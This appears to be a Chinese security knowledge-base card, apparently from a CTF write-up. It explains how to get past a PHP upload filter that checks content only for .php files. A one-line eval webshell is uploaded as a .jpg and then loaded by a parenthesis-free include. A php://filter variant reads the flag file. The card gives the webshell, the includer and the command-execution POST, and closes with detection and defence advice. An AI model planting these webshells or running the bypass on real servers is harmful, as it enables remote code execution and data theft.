---
id: web-php-file-inclusion-upload-jpg-no-paren-include-suffix-scoped-filter
title: 上传内容过滤只查 php 后缀：把 eval 马放 jpg，再用无括号 include 引用执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: upload-jpg-include-no-parentheses-suffix-scoped-content-filter-bypass
tags:
- php
- file-upload
- file-inclusion
- lfi
- bypass
- webshell
- no-parentheses
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1174
  verified_at: '2026-12-13T17:12:33+08:00'
  notes: 已对照原文全文及全部61张图片核对，上传源码黑名单、jpg 马与无括号 include PoC、php://filter 单文件变体均与原文一致
url: /docs/web/php/file-inclusion/web-php-file-inclusion-upload-jpg-no-paren-include-suffix-scoped-filter/
draft: false
kb_aliases:
- 图片马无括号包含
- include 省略括号绕过
- 内容过滤只查 php 后缀
- jpg 木马 + include
- php://filter base64 拼接 flag
---

## 一句话结论

上传点允许 php 后缀但内容黑名单只对 php/php3-5 生效（禁用 `eval`、`[ ]`、`( )`、`@ { } * + | url flag` 等）时，可把 `<?php eval($_POST[1]);?>` 写成 jpg 上传（jpg 不检查内容），再上传一个只含无括号 `include '...jpg';` 的 php 文件（不含任何被禁字符）来包含执行；单文件变体用 `include"php://filter/convert.base64-encode/resource=/fl"."ag";` 直接读取文件。

## 原理

- **过滤按后缀分支**：源码 `$allowedExtensions = ['txt','jpg','png','jpeg','gif','php']`，仅当 `$ext` 在 `$checkExtensions = ['php','php3','php4','php5']` 中时才逐行读取上传内容并匹配 `$dangerous = array('eval',"[","]","`","*","+","|","url","flag","{","}","@","(",")")`。因此 `.jpg` 的字节完全不受内容过滤，PHP 代码可以原样落盘。
- **内容过滤只作用于 php，但语法留了口子**：`include` 不是关键字黑名单成员，且 PHP 的 include 语句可以省略括号——`include 'file';` 等价于 `include('file');`。上传的 php 文件只写 `include '../<hash>/<file>.jpg';`，不出现 `(`、`)`、`[`、`]`、`eval` 等任何被禁字符，顺利通过过滤。
- **include 不关心扩展名**：`include` 把目标文件内容按 PHP 解析，jpg 里的 `<?php eval($_POST[1]);?>` 被执行，等价于拿到一句话木马。
- **单文件变体同样利用语法**：`include"php://filter/convert.base64-encode/resource=/fl"."ag";` 无括号、无被禁符号；`php://filter/convert.base64-encode` 把目标文件内容 base64 输出；`"/fl"."ag"` 用字符串拼接拆开 `flag` 关键词，绕过 `flag` 子串检查。
- **为什么成立**：内容过滤的作用域（只查脚本后缀）与代码执行入口（include 任意后缀文件）不一致；黑名单按关键词而非语法结构匹配，漏掉了无括号 include 与字符串拼接这两种合法写法。

## 触发条件

- 上传点允许图片与 php 后缀，且内容检查只对部分脚本后缀生效。
- 上传目录可被 Web 访问，或存在可访问上传文件的路径/回显。
- PHP 的 include 可省略括号（所有 PHP 版本均支持），且未禁用 `php://filter`。
- 过滤黑名单未覆盖 `include`、`require`、`.`、`/`、单引号等必要字符。

## 利用步骤

1. 读取源码或通过错误回显确认：允许的后缀列表、`$checkExtensions` 范围、`$dangerous` 黑名单。
2. 上传 `myshell.jpg`，内容为 `<?php eval($_POST[1]);echo 'include success!!!'?>`；jpg 不在检查范围，直接成功，记录返回路径。
3. 上传 `myshell.php`，内容为 `<?php include '../<hash>/<file>.jpg'; echo 'this is include'; ?>`，注意路径与内容不能含 `[ ] ( ) eval flag` 等被禁词。
4. 访问 `myshell.php`，页面出现 `include success!!!` 说明包含执行；POST `1=system('tac /f*');` 执行命令。
5. 或改用单文件变体：上传内容为 `<?php include"php://filter/convert.base64-encode/resource=/fl"."ag";` 的 php，访问后得到 base64，解码即目标文件内容。

## PoC

```text
# 1) jpg 马（内容过滤不检查 jpg）
<?php eval($_POST[1]);echo 'include success!!!'?>

# 2) php 包含器（无括号、无被禁字符）
<?php
include '../a3a3ba08c46190b5eb693450637552d5/c8f8f62b73b118b60546893b80b08a48.jpg';
echo 'this is include';
?>

# 3) 访问包含器并执行
POST /uploads/<hash>/<file>.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

1=system('tac /f*');
```

```text
# 单文件读文件变体
<?php include"php://filter/convert.base64-encode/resource=/fl"."ag";
```

## 变体与关联

- 关联：[[web-php-file-inclusion-upload-jpg-script-tag-lfi]] 同为「图片马 + include 执行」，但该卡的过滤点是内容里的 `<?php`，用 `<script language="PHP">` 绕过；本卡的过滤点是「只查 php 后缀的内容黑名单」，用无括号 include + 未检查后缀绕过，两者触发条件与绕过机制不同。
- 关联：[[web-php-file-inclusion-thinkphp-include-file-upload-txt-include-write-shell]]（上传 txt 再包含）、[[web-php-file-inclusion-php-filter-base64-source-read]]（php://filter base64 读文件）。
- 变体：include 被过滤时用 `require`/`include_once`；括号过滤可用无括号语法；`flag` 用字符串拼接、注释、大小写或通配路径绕过；jpg 可加 `GIF89a`/`\xFF\xD8` 头伪装图片。
- 变体：若上传的 php 可被随机重命名且路径不可知，可从响应、前端源码或目录遍历获取真实路径后再包含。
- 边界：内容过滤对所有后缀生效、include allowlist 限制目录/协议、上传目录不可访问或文件被重新编码时失效。

## 检测与防御

- 上传校验必须在服务端对所有文件统一执行：扩展名白名单、MIME/魔数校验与真实图片解码，不能按后缀跳过内容检查。
- 上传文件重命名为随机名并存放在 Web 根目录之外；上传目录禁止脚本解析。
- 禁止 `include` 用户可控路径，使用固定映射表；禁用 `php://filter` 等包装器进入 include；开启 `open_basedir`。
- 检测：上传文件中即使后缀为 jpg 仍出现 `<?php`/`eval` 字节；php 文件中出现 `include '*.jpg'`、`php://filter`、字符串拼接的 `fl`+`ag`；同一会话连续上传图片与 php 后访问 php；页面返回 `include success` 类标记或 base64 大段数据。
